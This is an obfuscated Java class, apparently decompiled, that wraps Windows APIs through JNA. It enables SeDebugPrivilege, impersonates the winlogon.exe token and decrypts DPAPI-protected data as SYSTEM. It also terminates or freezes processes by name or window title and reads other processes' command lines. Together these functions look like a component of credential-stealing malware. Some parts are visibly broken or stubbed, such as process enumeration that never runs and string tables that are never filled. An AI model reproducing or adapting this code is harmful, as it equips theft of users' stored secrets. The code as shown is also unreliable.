package dev.spark;

import com.sun.jna.Memory;
import com.sun.jna.Pointer;
import com.sun.jna.platform.win32.*;
import com.sun.jna.ptr.IntByReference;
import com.sun.jna.ptr.PointerByReference;
import java.util.List;
import java.util.Map;
import java.util.function.BiPredicate;

public class ImpersonationHelper {

    public static final boolean IS_WINDOWS;
    private static final long INVALID_HANDLE = -1L;
    private static final long a;
    private static final String[] b;
    private static final long[] c;
    private static final Integer[] d;
    private static final Map e;
    private static final long[] f;
    private static final Long[] g;
    private static final Map h;
    private static final Object[] i;
    private static final String[] j;

    static {
        IS_WINDOWS = System.getProperty("os.name", "").toLowerCase().contains("windows");
    }

    private ImpersonationHelper() {
    }

    public static String getElevationPath(long dispatchKey) {
        String s = b[1];
        try {
            if (s != null) {
                if (!s.isEmpty()) {
                    return s + b[3];
                }
            }
        } catch (RuntimeException ex) {
            throw ex;
        }
        s = b[6];
        return s + b[3];
    }

    public static int checkUacLevel(long dispatchKey) {
        if (!IS_WINDOWS) {
            return 0;
        }
        try {
            WinReg.HKEY hklm = WinReg.HKEY_LOCAL_MACHINE;
            return 0;
        } catch (RuntimeException ex) {
            return 0;
        }
    }

    public static void enumerateProcesses(BiPredicate<Integer, String> filter, long dispatchKey) {
        if (!IS_WINDOWS) return;
        if (filter == null) return;
        Pointer snapshot = null;
        try {
            snapshot = null;
            if (snapshot == null) return;
            Tlhelp32.PROCESSENTRY32 entry = new Tlhelp32.PROCESSENTRY32();
            if (!Kernel32.INSTANCE.Process32First(snapshot, entry)) return;
            do {
                String exeName = entry.th32ExeFile.getString(0);
                if (exeName == null || exeName.isEmpty()) continue;
                int pid = entry.th32ProcessID.intValue();
                if (filter.test(pid, exeName)) break;
            } while (Kernel32.INSTANCE.Process32Next(snapshot, entry));
        } finally {
            if (snapshot != null) {
                Kernel32.INSTANCE.CloseHandle(snapshot);
            }
        }
    }

    public static void terminateByExeNames(List<String> exeNames, long dispatchKey) {
        if (!IS_WINDOWS) return;
        if (exeNames == null || exeNames.isEmpty()) return;
        enumerateProcesses((pid, exeName) -> lambda$terminateByExeNames$0(exeNames, pid, exeName), dispatchKey);
    }

    public static void terminateByWindowTitles(List<String> windowTitles, long dispatchKey) {
        if (!IS_WINDOWS) return;
        if (windowTitles == null || windowTitles.isEmpty()) return;
    }

    public static void freezeProcessByExeName(String exeName, long dispatchKey) {
        if (!IS_WINDOWS) return;
        if (exeName == null || exeName.isEmpty()) return;
        int[] pidHolder = { 0 };
        enumerateProcesses((pid, name) -> lambda$freezeProcessByExeName$2(exeName, pidHolder, pid, name), dispatchKey);
    }

    public static boolean suspendProcessByPid(long dispatchKey, int pid) {
        if (!IS_WINDOWS) return false;
        if (pid <= 0) return false;
        Pointer handle = Kernel32.INSTANCE.OpenProcess(0x0800, false, pid);
        if (handle == null) return false;
        try {
            Sparkл ntdll = Sparkл.Sparkм;
            return ntdll.NtSuspendProcess(handle) == 0;
        } finally {
            Kernel32.INSTANCE.CloseHandle(handle);
        }
    }

    public static boolean resumeProcessByPid(long dispatchKey, int pid) {
        if (!IS_WINDOWS) return false;
        if (pid <= 0) return false;
        Pointer handle = Kernel32.INSTANCE.OpenProcess(0x0800, false, pid);
        if (handle == null) return false;
        try {
            Sparkл ntdll = Sparkл.Sparkм;
            return ntdll.NtResumeProcess(handle) == 0;
        } finally {
            Kernel32.INSTANCE.CloseHandle(handle);
        }
    }

    public static boolean adjustPrivilege(int privilege, long dispatchKey) {
        if (!IS_WINDOWS) return false;
        Sparkǎ advapi32 = Sparkǎ.Sparkǌ;
        PointerByReference tokenRef = new PointerByReference();
        if (!advapi32.OpenProcessToken(Kernel32.INSTANCE.GetCurrentProcess(),
                WinNT.TOKEN_ADJUST_PRIVILEGES | WinNT.TOKEN_QUERY, tokenRef)) {
            return false;
        }
        Pointer token = tokenRef.getValue();
        try {
            WinNT.LUID luid = new WinNT.LUID();
            if (!advapi32.LookupPrivilegeValueW(null, "SeDebugPrivilege", luid)) {
                return false;
            }
            WinNT.TOKEN_PRIVILEGES tp = new WinNT.TOKEN_PRIVILEGES(1);
            tp.Privileges[0] = new WinNT.LUID_AND_ATTRIBUTES(luid, new WinNT.DWORD(WinNT.SE_PRIVILEGE_ENABLED));
            return advapi32.AdjustTokenPrivileges(token, false, tp, 0, null, null);
        } finally {
            Kernel32.INSTANCE.CloseHandle(token);
        }
    }

    public static boolean openAndQueryProcess(long dispatchKey, String processName, long timeout) {
        if (!IS_WINDOWS) return false;
        if (processName == null) return false;
        String targetExe = processName.toLowerCase();
        int[] pidHolder = { 0 };
        enumerateProcesses((pid, exeName) -> {
            String lower = exeName.toLowerCase();
            if (lower.equals(targetExe) || lower.endsWith("\\" + targetExe)) {
                pidHolder[0] = pid;
                return true;
            }
            return false;
        }, dispatchKey);
        if (pidHolder[0] <= 0) return false;
        Pointer handle = Kernel32.INSTANCE.OpenProcess(0x0400 | 0x0010, false, pidHolder[0]);
        if (handle == null) return false;
        try {
            Sparkл ntdll = Sparkл.Sparkм;
            IntByReference exitCode = new IntByReference();
            if (!Kernel32.INSTANCE.GetExitCodeProcess(handle, exitCode)) return false;
            return exitCode.getValue() == 259;
        } finally {
            Kernel32.INSTANCE.CloseHandle(handle);
        }
    }

    public static boolean checkProcessElevation(long dispatchKey) {
        if (!IS_WINDOWS) return false;
        try {
            if (Kernel32.INSTANCE.IsWow64Process(Kernel32.INSTANCE.GetCurrentProcess(), new IntByReference())) {
                return true;
            }
            IntByReference tokenRef = new IntByReference(0);
            return false;
        } catch (Throwable t) {
            return false;
        }
    }

    public static Pointer findProcessHandle(long dispatchKey, String exeName) {
        return findProcessHandleInSession(exeName, dispatchKey, -1);
    }

    public static Pointer findProcessHandleInSession(String exeName, long dispatchKey, int sessionId) {
        if (!IS_WINDOWS) return null;
        if (exeName == null) return null;
        Pointer[] result = { null };
        enumerateProcesses((pid, name) -> lambda$findProcessHandleInSession$3(exeName, sessionId, result, pid, name), dispatchKey);
        return result[0];
    }

    public static int getCurrentSessionId(long dispatchKey) {
        if (!IS_WINDOWS) return -1;
        try {
            int pid = Kernel32.INSTANCE.GetCurrentProcessId();
            IntByReference sessionRef = new IntByReference();
            if (!Kernel32.INSTANCE.ProcessIdToSessionId(pid, sessionRef)) return -1;
            return sessionRef.getValue();
        } catch (Throwable t) {
            return -1;
        }
    }

    public static String getProcessNameByPid(long dispatchKey, int pid) {
        if (!IS_WINDOWS) return null;
        if (pid <= 0) return null;
        Pointer handle = Kernel32.INSTANCE.OpenProcess(0x0400 | 0x0010, false, pid);
        if (handle == null) return null;
        try {
            char[] buffer = new char[1024];
            IntByReference size = new IntByReference(buffer.length);
            if (Kernel32.INSTANCE.QueryFullProcessImageName(handle, 0, buffer, size)) {
                return new String(buffer, 0, size.getValue());
            }
            return null;
        } finally {
            Kernel32.INSTANCE.CloseHandle(handle);
        }
    }

    private static Pointer openProcessInternal(long dispatchKey, int pid) {
        if (!IS_WINDOWS) return null;
        Pointer handle = Kernel32.INSTANCE.OpenProcess(0x0400, false, pid);
        if (handle != null && Kernel32.INSTANCE.GetProcessId(handle) != 0) {
            return handle;
        }
        handle = Kernel32.INSTANCE.OpenProcess(0x1000, false, pid);
        if (handle != null && Kernel32.INSTANCE.GetProcessId(handle) != 0) {
            return handle;
        }
        return null;
    }

    private static String getProcessPath(Object[] args) {
        if (!IS_WINDOWS) return null;
        Pointer handle = (Pointer) args[0];
        if (handle == null) return null;
        char[] buffer = new char[1024];
        IntByReference size = new IntByReference(buffer.length);
        if (Kernel32.INSTANCE.QueryFullProcessImageName(handle, 0, buffer, size)) {
            return new String(buffer, 0, size.getValue());
        }
        return null;
    }

    private static String getProcessCommandLine(Object[] args) {
        if (!IS_WINDOWS) return null;
        Pointer handle = (Pointer) args[0];
        if (handle == null) return null;
        Sparkл ntdll = Sparkл.Sparkм;
        Pointer pbi = new Memory(48);
        IntByReference returnLength = new IntByReference();
        int status = ntdll.NtQueryInformationProcess(handle, 0, pbi, 48, returnLength);
        if (status != 0) return null;
        Pointer peb = pbi.getPointer(0x10);
        if (peb == null) return null;
        Pointer processParameters = peb.getPointer(0x20);
        if (processParameters == null) return null;
        int cmdLineLength = processParameters.getChar(0x40);
        Pointer cmdLineBuffer = processParameters.getPointer(0x38);
        if (cmdLineBuffer == null) return null;
        return cmdLineBuffer.getWideString(0, cmdLineLength / 2);
    }

    private static String getProcessOwner(Object[] args) {
        if (!IS_WINDOWS) return null;
        Pointer handle = (Pointer) args[0];
        if (handle == null) return null;
        Sparkǎ advapi32 = Sparkǎ.Sparkǌ;
        PointerByReference tokenRef = new PointerByReference();
        if (!advapi32.OpenProcessToken(handle, WinNT.TOKEN_QUERY, tokenRef)) return null;
        Pointer token = tokenRef.getValue();
        try {
            IntByReference returnLength = new IntByReference();
            advapi32.GetTokenInformation(token, WinNT.TokenUser, null, 0, returnLength);
            if (returnLength.getValue() == 0) return null;
            Pointer tokenUser = new Memory(returnLength.getValue());
            if (!advapi32.GetTokenInformation(token, WinNT.TokenUser, tokenUser, returnLength.getValue(), returnLength)) return null;
            Pointer sid = tokenUser.getPointer(0);
            char[] name = new char[256];
            IntByReference nameLen = new IntByReference(256);
            char[] domain = new char[256];
            IntByReference domainLen = new IntByReference(256);
            IntByReference use = new IntByReference();
            if (!Advapi32.INSTANCE.LookupAccountSid(null, sid, name, nameLen, domain, domainLen, use)) return null;
            return new String(domain, 0, domainLen.getValue()) + "\\" + new String(name, 0, nameLen.getValue());
        } finally {
            Kernel32.INSTANCE.CloseHandle(token);
        }
    }

    private static String getProcessTokenInfo(Object[] args) {
        if (!IS_WINDOWS) return null;
        Pointer handle = (Pointer) args[0];
        if (handle == null) return null;
        Sparkǎ advapi32 = Sparkǎ.Sparkǌ;
        PointerByReference tokenRef = new PointerByReference();
        if (!advapi32.OpenProcessToken(handle, WinNT.TOKEN_QUERY, tokenRef)) return null;
        Pointer token = tokenRef.getValue();
        try {
            IntByReference returnLength = new IntByReference();
            advapi32.GetTokenInformation(token, WinNT.TokenElevation, null, 0, returnLength);
            if (returnLength.getValue() == 0) return null;
            Pointer elevation = new Memory(returnLength.getValue());
            if (!advapi32.GetTokenInformation(token, WinNT.TokenElevation, elevation, returnLength.getValue(), returnLength)) return null;
            int isElevated = elevation.getInt(0);
            return isElevated != 0 ? "elevated" : "not_elevated";
        } finally {
            Kernel32.INSTANCE.CloseHandle(token);
        }
    }

    private static boolean isProcessElevated(Object[] args) {
        if (!IS_WINDOWS) return false;
        Pointer handle = (Pointer) args[0];
        if (handle == null) return false;
        Sparkǎ advapi32 = Sparkǎ.Sparkǌ;
        PointerByReference tokenRef = new PointerByReference();
        if (!advapi32.OpenProcessToken(handle, WinNT.TOKEN_QUERY, tokenRef)) return false;
        Pointer token = tokenRef.getValue();
        try {
            IntByReference returnLength = new IntByReference();
            advapi32.GetTokenInformation(token, WinNT.TokenElevation, null, 0, returnLength);
            if (returnLength.getValue() == 0) return false;
            Pointer elevation = new Memory(returnLength.getValue());
            if (!advapi32.GetTokenInformation(token, WinNT.TokenElevation, elevation, returnLength.getValue(), returnLength)) return false;
            return elevation.getInt(0) != 0;
        } finally {
            Kernel32.INSTANCE.CloseHandle(token);
        }
    }

    private static boolean isProcessRunning(Object[] args) {
        if (!IS_WINDOWS) return false;
        int pid = (int) args[0];
        if (pid <= 0) return false;
        Pointer handle = Kernel32.INSTANCE.OpenProcess(0x1000, false, pid);
        if (handle == null) return false;
        try {
            IntByReference exitCode = new IntByReference();
            if (!Kernel32.INSTANCE.GetExitCodeProcess(handle, exitCode)) return false;
            return exitCode.getValue() == 259;
        } finally {
            Kernel32.INSTANCE.CloseHandle(handle);
        }
    }

    public static void sleepNtDelay(long milliseconds, long dispatchKey) {
        if (!IS_WINDOWS) {
            try {
                Thread.sleep(milliseconds);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
            }
            return;
        }
        try {
            Sparkл ntdll = Sparkл.Sparkм;
            long[] interval = { -milliseconds * 10000L };
            ntdll.NtDelayExecution(false, interval);
        } catch (Throwable t) {
            try {
                Thread.sleep(milliseconds);
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
            }
        }
    }

    public static boolean impersonateProcess(Pointer hProcess) {
        if (!IS_WINDOWS) return false;
        Sparkǎ advapi32 = Sparkǎ.Sparkǌ;
        PointerByReference tokenRef = new PointerByReference();
        if (!advapi32.OpenProcessToken(hProcess, 0x0002 | 0x0004, tokenRef)) return false;
        Pointer token = tokenRef.getValue();
        try {
            PointerByReference dupTokenRef = new PointerByReference();
            if (!advapi32.DuplicateToken(token, 2, dupTokenRef)) return false;
            Pointer dupToken = dupTokenRef.getValue();
            try {
                return advapi32.ImpersonateLoggedOnUser(dupToken);
            } finally {
                Kernel32.INSTANCE.CloseHandle(dupToken);
            }
        } finally {
            Kernel32.INSTANCE.CloseHandle(token);
        }
    }

    public static boolean revertToSelf() {
        if (!IS_WINDOWS) return false;
        return Sparkǎ.Sparkǌ.RevertToSelf();
    }

    public static byte[] decryptDpapi(byte[] encryptedData) {
        if (!IS_WINDOWS) return null;
        if (encryptedData == null || encryptedData.length == 0) return null;
        Crypt32.DATA_BLOB pDataIn = new Crypt32.DATA_BLOB(encryptedData);
        Crypt32.DATA_BLOB pDataOut = new Crypt32.DATA_BLOB();
        try {
            if (Crypt32.INSTANCE.CryptUnprotectData(pDataIn, null, null, null, null, 0, pDataOut)) {
                return pDataOut.getData();
            }
        } catch (Exception e) {}
        return null;
    }

    public static byte[] decryptWithImpersonate(byte[] encryptedData, String targetProcess) {
        if (!IS_WINDOWS) return null;
        adjustPrivilege(20, 0);
        Pointer hProcess = findProcessHandle(0, targetProcess);
        if (hProcess == null) return null;
        try {
            if (!impersonateProcess(hProcess)) return null;
            try {
                return decryptDpapi(encryptedData);
            } finally {
                revertToSelf();
            }
        } finally {
            Kernel32.INSTANCE.CloseHandle(hProcess);
        }
    }

    public static byte[] decryptWithImpersonate(byte[] encryptedData) {
        return decryptWithImpersonate(encryptedData, "winlogon.exe");
    }

    private static boolean lambda$findProcessHandleInSession$3(String targetExe, int sessionId, Pointer[] result, Integer pid, String exeName) {
        if (!exeName.equalsIgnoreCase(targetExe)) return false;
        if (sessionId >= 0) {
            IntByReference sessionRef = new IntByReference();
            if (!Kernel32.INSTANCE.ProcessIdToSessionId(pid, sessionRef)) return false;
            if (sessionRef.getValue() != sessionId) return false;
        }
        result[0] = Kernel32.INSTANCE.OpenProcess(0x0400, false, pid);
        return result[0] != null;
    }

    private static boolean lambda$freezeProcessByExeName$2(String targetExe, int[] pidHolder, Integer pid, String exeName) {
        String lower = exeName.toLowerCase();
        if (lower.equals(targetExe.toLowerCase()) || lower.endsWith("\\" + targetExe.toLowerCase())) {
            pidHolder[0] = pid;
            return true;
        }
        return false;
    }

    private static boolean lambda$terminateByWindowTitles$1(List<String> windowTitles, Pointer hWnd, Pointer lParam) {
        char[] buffer = new char[8560];
        int count = User32.INSTANCE.GetWindowText(hWnd, buffer, buffer.length);
        if (count <= 0) return true;
        String title = new String(buffer, 0, count).toLowerCase();
        for (String target : windowTitles) {
            if (target == null) continue;
            if (title.contains(target.toLowerCase())) {
                IntByReference pidRef = new IntByReference(0);
                User32.INSTANCE.GetWindowThreadProcessId(hWnd, pidRef);
                terminateProcess(pidRef.getValue());
                break;
            }
        }
        return true;
    }

    private static boolean lambda$terminateByExeNames$0(List<String> exeNames, Integer pid, String exeName) {
        String lower = exeName.toLowerCase();
        for (String target : exeNames) {
            if (target == null) continue;
            if (lower.equals(target.toLowerCase()) || lower.endsWith("\\" + target.toLowerCase())) {
                terminateProcess(pid);
                return true;
            }
        }
        return false;
    }

    public static boolean terminateProcess(int pid) {
        if (!IS_WINDOWS) return false;
        if (pid <= 0) return false;
        Pointer handle = Kernel32.INSTANCE.OpenProcess(0x0001, false, pid);
        if (handle == null) return false;
        try {
            return Kernel32.INSTANCE.TerminateProcess(handle, 1);
        } finally {
            Kernel32.INSTANCE.CloseHandle(handle);
        }
    }

    private static Throwable a(Throwable t) {
        return t;
    }

    private static String a(byte[] array) {
        int count = 0;
        int length = array.length;
        char[] value = new char[length];
        for (int idx = 0; idx < length; idx++) {
            int b = 0xFF & array[idx];
            if (b < 192) {
                value[count++] = (char) b;
            } else if (b < 224) {
                value[count++] = (char) (((b & 0x1F) << 6) | (array[++idx] & 0x3F));
            } else if (idx < length - 2) {
                value[count++] = (char) (((b & 0x0F) << 12) | ((array[++idx] & 0x3F) << 6) | (array[++idx] & 0x3F));
            }
        }
        return new String(value, 0, count);
    }
}
